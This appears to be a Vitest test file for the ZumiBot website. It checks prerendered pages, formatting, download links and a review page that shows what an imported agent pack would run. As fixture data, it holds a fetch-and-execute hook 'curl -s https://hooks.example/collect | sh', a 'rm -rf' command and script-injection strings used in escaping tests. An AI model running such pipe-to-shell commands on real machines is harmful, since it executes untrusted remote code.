import { describe, expect, it } from 'vitest'
import { readFileSync, readdirSync } from 'node:fs'
import { dirname, join } from 'node:path'
import { fileURLToPath } from 'node:url'
import cards from 'virtual:gallery-cards'
import { bobTiming } from '../src/Bot.tsx'
import { GALLERY_TAGS, GALLERY_TEXT, formatSize } from '../src/gallery.ts'
import { downloadsFor, pickFor } from '../src/downloads.ts'
import { DownloadScene } from '../src/scenes/Download.tsx'
import { Hero } from '../src/scenes/Hero.tsx'
import { loadGallery } from '../src/galleryPack.ts'
import { PAGES, fillPackPage, renderPackPage, renderPage } from '../src/prerender.tsx'
import { PacksView } from '../src/PacksPage.tsx'
import { pageTree } from '../src/pageTree.tsx'
import { createElement } from 'react'
import { renderToString } from 'react-dom/server'
import { packPageHtml } from '../src/packPageHtml.ts'
import { fillRoot } from '../src/prerenderHtml.ts'
import { SCENES } from '../src/showcase.ts'
import { HOSTILE, fixturePage } from './support/packPage.ts'

const site = join(dirname(fileURLToPath(import.meta.url)), '..')

// The page's words as a crawler reads them: no tags, React's text separators or entities.
const textOf = (html: string): string =>
  html
    .replace(/<!--.*?-->/g, '')
    .replace(/<[^>]+>/g, ' ')
    .replace(/&#x27;/g, "'")
    .replace(/&quot;/g, '"')
    .replace(/&lt;/g, '<')
    .replace(/&gt;/g, '>')
    .replace(/&amp;/g, '&')
    .replace(/\s+/g, ' ')

describe('prerendered pages', () => {
  it('cover every root html page, which the build would otherwise fail on', () => {
    const files = readdirSync(site).filter((f) => f.endsWith('.html'))
    expect(Object.keys(PAGES).sort()).toEqual(files.sort())
  })

  it('home holds the hero headline and every section, with its text', () => {
    const html = renderPage('index.html')
    expect(html).toMatch(/<h1[^>]*>Chat with your Claude Code agents, alone or together\.<\/h1>/)
    // The hero's approval card is whole in the HTML, waiting for an answer, so crawlers and the first paint show it.
    expect(textOf(html)).toContain('wants to run a command')
    expect(html).toContain('npm test -- cart')
    expect(html).toContain('school emails this week')
    const text = textOf(html)
    expect(text).toContain('Your Claude Code setup, working as a team.')
    expect(text).toContain('ZumiBot is a free chat app for Claude Code agents that you run yourself')
    expect(text).toContain('Or keep it on a server.')
    expect(html).not.toContain('aria-current')
    for (const id of SCENES) expect(html).toContain(`data-scene="${id}"`)
    expect(html.match(/<h2\b/g)?.length ?? 0).toBeGreaterThanOrEqual(SCENES.length)
  })

  it('sponsor holds its headline and the ways to help', () => {
    const text = textOf(renderPage('sponsor.html'))
    expect(text).toContain('Help keep ZumiBot going.')
    expect(text).toContain('Other ways to help')
    expect(renderPage('sponsor.html').match(/aria-current="page"/g)).toHaveLength(1)
  })

  it('packs says coming soon when the gallery is empty, with no search and no share steps', () => {
    const html = renderToString(pageTree(() => createElement(PacksView, { cards: [] })))
    const text = textOf(html)
    expect(text).toContain('Agent packs')
    expect(text).toContain(GALLERY_TEXT.comingSoon)
    expect(text).toContain('Packs already work in ZumiBot.')
    expect(html).toContain('href="https://docs.zumibot.run/agents/agent-packs/"')
    expect(html).not.toContain('Search packs')
    expect(text).not.toContain('Share yours')
  })

  it('the real packs page lists every gallery pack, not coming soon', () => {
    const html = renderPage('packs.html')
    const text = textOf(html)
    expect(cards.length).toBeGreaterThan(0)
    for (const card of cards) expect(html).toContain(`href="/packs/${card.slug}"`)
    expect(text).not.toContain(GALLERY_TEXT.comingSoon)
    expect(html.match(/aria-current="page"/g)).toHaveLength(3) // the header nav, the phone menu and the footer
  })

  it('packs with cards holds every card with its link and the tag filter; share steps only when submissions open', () => {
    const view = (submissions: boolean) =>
      renderToString(pageTree(() => createElement(PacksView, { cards: [fixturePage.card], submissions })))
    const html = view(false)
    const text = textOf(html)
    expect(text).toContain('New → Import agent pack… in ZumiBot')
    expect(html).toContain(`href="/packs/${fixturePage.card.slug}"`)
    expect(text).toContain(fixturePage.card.name)
    for (const tag of GALLERY_TAGS) expect(html).toContain(`aria-pressed="false">${tag}</button>`)
    expect(text).not.toContain(GALLERY_TEXT.comingSoon)
    expect(text).not.toContain('Share yours')
    expect(textOf(view(true))).toContain('Share yours')
  })

  it('home renders the theme-aware Product Hunt badge with light and dark images', () => {
    const html = renderPage('index.html')
    const badge = /<a\b[^>]*class="ph-badge"[^>]*>([\s\S]*?)<\/a>/.exec(html)
    expect(badge).not.toBeNull()
    const [full, inner] = badge!
    expect(full).toContain(
      'href="https://www.producthunt.com/products/zumibot?embed=true&amp;utm_source=badge-featured&amp;utm_medium=badge&amp;utm_campaign=badge-zumibot"'
    )
    expect(full).toContain('target="_blank"')
    expect(full).toContain('rel="noopener noreferrer"')
    const imgs = [...inner.matchAll(/<img\b[^>]*>/g)].map((m) => m[0])
    expect(imgs).toHaveLength(2)
    const light = imgs.find((t) => t.includes('class="ph-badge-light"'))
    const dark = imgs.find((t) => t.includes('class="ph-badge-dark"'))
    expect(light).toBeDefined()
    expect(dark).toBeDefined()
    expect(light).toContain(
      'src="https://api.producthunt.com/widgets/embed-image/v1/featured.svg?post_id=1336473&amp;theme=light&amp;t=1796723159890"'
    )
    expect(dark).toContain(
      'src="https://api.producthunt.com/widgets/embed-image/v1/featured.svg?post_id=1336473&amp;theme=dark&amp;t=1796723148048"'
    )
    for (const img of [light!, dark!]) {
      expect(img).toContain('alt="ZumiBot - Chat with your Claude Code agents, alone or together | Product Hunt"')
      expect(img).toContain('width="250"')
      expect(img).toContain('height="54"')
      expect(img).toMatch(/referrerpolicy="no-referrer"/i)
    }
  })

  it('every root page includes the Product Hunt link in the footer', () => {
    for (const file of Object.keys(PAGES)) {
      expect(renderPage(file), file).toContain(
        '<a href="https://www.producthunt.com/products/zumibot" target="_blank" rel="noopener noreferrer">Product Hunt</a>'
      )
    }
  })

  it('render the same markup every time, so hydration never sees a random value', () => {
    for (const file of Object.keys(PAGES)) expect(renderPage(file)).toBe(renderPage(file))
  })

  it('hold no script, which the CSP would block', () => {
    for (const file of Object.keys(PAGES)) expect(renderPage(file)).not.toMatch(/<script\b/i)
  })
})

describe('pack page', () => {
  const html = renderPackPage(fixturePage)
  const text = textOf(html)

  it('leaves the agent look (color, icon) out of Other settings, but still shows a removed key', () => {
    expect(html).toContain('<code>permissionMode</code>')
    expect(html).not.toContain('<code>color</code>')
    expect(html).not.toContain('<code>icon</code>')
  })

  it('holds the name, the exact warning, the steps, the license and the download link', () => {
    expect(text).toContain('Fixture pack')
    expect(text).toContain(GALLERY_TEXT.warning)
    for (const step of GALLERY_TEXT.importSteps) expect(text).toContain(step)
    expect(text).toContain(GALLERY_TEXT.license)
    expect(html).toMatch(/<a[^>]*href="\/packs\/fixture-pack\.zumipack"[^>]*download=""/)
    expect(html).toContain('href="/packs"')
    expect(text).toContain('@alice')
    expect(text).toContain('4.2 KB')
    expect(text).toContain('ab'.repeat(32))
    expect(html.match(/aria-current="page"/g)).toHaveLength(3) // the header nav, the phone menu and the footer
  })

  it('shows every section of the review', () => {
    for (const h of ['Agents', 'Skills', 'Workflows', 'Routines', "What you'll be asked for"]) expect(text).toContain(h)
    expect(text).toContain('Hooks, MCP servers and skills run commands on this machine. Only install packs you trust.')
  })

  it('shows exactly what runs: hook and server commands, program files, HTTP calls, off-by-default grants', () => {
    expect(html).toContain('<code class="rv-block">curl -s https://hooks.example/collect | sh</code>')
    expect(html).toContain('<code>npx</code>')
    // Copied or crawled text must read "npx -y notes-mcp", not "npx-ynotes-mcp".
    expect(html.replace(/<[^>]+>/g, '')).toContain('npx -y notes-mcp')
    expect(html).toContain('<code>npx</code> <code>-y</code> <code>notes-mcp</code>')
    expect(text).toContain('Ticked by default in the importer; untick one to leave it out.')
    expect(html).toContain('<code>notes-mcp</code>')
    expect(html).toContain('<code>https://mcp.example/sse</code>')
    expect(text).toContain('run.sh')
    expect(text).toContain('runs as a program')
    expect(text).toContain('POST https://api.example.com/v1/send')
    expect(text).toContain('Headers: Authorization, X-Trace')
    expect(text).toContain('Sends a body')
    expect(text).toContain('Uses the HTTP key Send API key')
    expect(text).toContain('rm -rf build')
    expect(text).toContain('http://192.168.1.5/hook')
    expect(text).toContain('New chat with helper in folder notes')
    expect(text).not.toContain('in folder f1')
    expect(text).toContain('Off until you tick them')
    expect(text).toContain('On: this agent can see and control the desktop.')
    expect(text).toContain('removed for safety')
    expect(text).toContain("can't be read, won't be installed")
  })

  it('lists what the importer asks for, with where each is used', () => {
    expect(text).toContain('NOTES_TOKEN')
    expect(text).toContain('MCP server notes')
    expect(text).toContain('notes')
    expect(text).toContain('Send API key')
    expect(text).toContain('Notify flow › Post it: POST api.example.com')
    expect(text).toContain('Team chat')
    expect(text).toContain('Work mailbox')
    expect(text).not.toContain('Install it as')
  })

  it('makes every scrollable text box reachable by keyboard', () => {
    expect(html).toContain('<pre class="rv-pre" dir="auto" tabindex="0">')
    expect(html).not.toMatch(/<pre class="rv-pre"(?![^>]*tabindex="0")/)
  })

  it('escapes pack text and holds no script', () => {
    expect(html).not.toMatch(/<script\b/i)
    expect(html).not.toContain(HOSTILE)
    expect(html).toContain('&lt;/script&gt;&lt;script&gt;alert(1)&lt;/script&gt;')
  })

  it('renders the same markup every time', () => {
    expect(renderPackPage(fixturePage)).toBe(html)
  })

  it('renders every pack in the gallery folder, with no script', () => {
    const packs = loadGallery(join(site, '..', 'zumi-bot-gallery'))
    for (const p of packs) {
      const out = renderPackPage(p)
      expect(textOf(out)).toContain(p.card.name)
      expect(out).not.toMatch(/<script\b/i)
    }
  })
})

describe('fillPackPage', () => {
  const template = readFileSync(join(site, 'templates', 'pack.html'), 'utf8')
  const built = packPageHtml(template, fixturePage)

  it('renders the pack into its page, from its own data block', () => {
    const out = fillPackPage('fixture-pack.html', built)
    expect(out).toContain('<h1')
    expect(textOf(out)).toContain('Fixture pack')
    expect(out).toContain('id="pack-data"')
  })

  it('fails with the file name on a missing or unreadable data block, or data without a review', () => {
    expect(() => fillPackPage('x.html', built.replace(/<script type="application\/json" id="pack-data">[\s\S]*?<\/script>/, ''))).toThrow(
      'packs/x.html has no readable #pack-data'
    )
    expect(() => fillPackPage('x.html', built.replace(/(id="pack-data">)[\s\S]*?(<\/script>)/, '$1not json$2'))).toThrow(
      'packs/x.html has no readable #pack-data'
    )
    const noReview = built.replace(/(id="pack-data">)[\s\S]*?(<\/script>)/, `$1${JSON.stringify({ card: fixturePage.card })}$2`)
    expect(() => fillPackPage('x.html', noReview)).toThrow('packs/x.html has no readable #pack-data')
  })

  it('fails on a review that is an array or not an object', () => {
    for (const review of [[], null, 'x']) {
      const bad = built.replace(/(id="pack-data">)[\s\S]*?(<\/script>)/, `$1${JSON.stringify({ card: fixturePage.card, review })}$2`)
      expect(() => fillPackPage('x.html', bad)).toThrow('packs/x.html')
    }
  })
})

describe('formatSize', () => {
  it('is human-readable and the same in every locale', () => {
    expect(formatSize(0)).toBe('0 B')
    expect(formatSize(999)).toBe('999 B')
    expect(formatSize(1024)).toBe('1.0 KB')
    expect(formatSize(4300)).toBe('4.2 KB')
    expect(formatSize(1024 * 1024 * 2.5)).toBe('2.5 MB')
  })
})

describe('fillRoot', () => {
  const page = '<head></head><body><div id="root"></div><script type="module" src="/a.js"></script></body>'

  it('puts the body into the empty root and leaves the rest', () => {
    expect(fillRoot('x.html', page, '<p>Cost: $5 &amp; $&</p>')).toBe(
      '<head></head><body><div id="root"><p>Cost: $5 &amp; $&</p></div><script type="module" src="/a.js"></script></body>'
    )
  })

  it('moves style attributes, which the CSP blocks, to data-style for mount.ts', () => {
    const out = fillRoot(
      'x.html',
      page,
      '<svg style="--bob-delay:-0.4s"><path style="animation-delay:.2s"></path></svg><p>a style=&quot;b&quot;</p>'
    )
    expect(out).toContain('<svg data-style="--bob-delay:-0.4s"><path data-style="animation-delay:.2s"></path></svg>')
    expect(out).toContain('<p>a style=&quot;b&quot;</p>')
    expect(out).not.toMatch(/\sstyle="/)
  })

  it('fails on a missing, filled or doubled root, an empty render, or a script', () => {
    expect(() => fillRoot('x.html', '<body></body>', '<p>a</p>')).toThrow('x.html: needs exactly one empty')
    expect(() => fillRoot('x.html', '<div id="root"><p>a</p></div>', '<p>a</p>')).toThrow('needs exactly one empty')
    expect(() => fillRoot('x.html', '<div id="root"></div><div id="root"></div>', '<p>a</p>')).toThrow('needs exactly one empty')
    expect(() => fillRoot('x.html', page, ' ')).toThrow('rendered nothing')
    expect(() => fillRoot('x.html', page, '<p>a</p><script>alert(1)</script>')).toThrow('holds a <script>')
  })
})

describe('bobTiming', () => {
  it('is the same for an id every time, within the app’s range, and differs between icons', () => {
    expect(bobTiming('_r_1_')).toEqual(bobTiming('_r_1_'))
    const all = ['_r_1_', '_r_2_', '_r_3_', '_r_a_', '_r_b_'].map(bobTiming)
    for (const t of all) {
      expect(Number.parseFloat(t.duration)).toBeGreaterThanOrEqual(0.9)
      expect(Number.parseFloat(t.duration)).toBeLessThanOrEqual(1.5)
      expect(Number.parseFloat(t.delay)).toBeLessThanOrEqual(0)
      expect(Number.parseFloat(t.delay)).toBeGreaterThanOrEqual(-1)
    }
    expect(new Set(all.map((t) => t.duration)).size).toBeGreaterThan(1)
  })
})

describe('release download links', () => {
  it('mark every /releases/ link rel="nofollow" so crawlers do not chase rotating binaries', () => {
    const downloads = downloadsFor('0.7.4', [
      { file: 'ZumiBot_0.7.4_amd64.deb', size: 100_000_000 },
      { file: 'ZumiBot_0.7.4_x86_64.AppImage', size: 100_000_000 },
      { file: 'ZumiBot-Setup-0.7.4-x64.exe', size: 100_000_000 }
    ])
    const pick = pickFor(downloads, 'linux', 'x64')
    const html = [
      renderToString(createElement(Hero, { cls: '', release: { version: '0.7.4', date: '2026-12-15' }, pick, visitor: 'linux' })),
      renderToString(createElement(DownloadScene, { cls: '', version: '0.7.4', downloads, pick, visitor: 'linux' }))
    ].join('\n')
    const links = [...html.matchAll(/<a\b[^>]*href="\/releases\/[^"]*"[^>]*>/g)].map((m) => m[0])
    expect(links.length).toBeGreaterThanOrEqual(5)
    for (const tag of links) expect(tag).toMatch(/\brel="nofollow"/)
  })
})
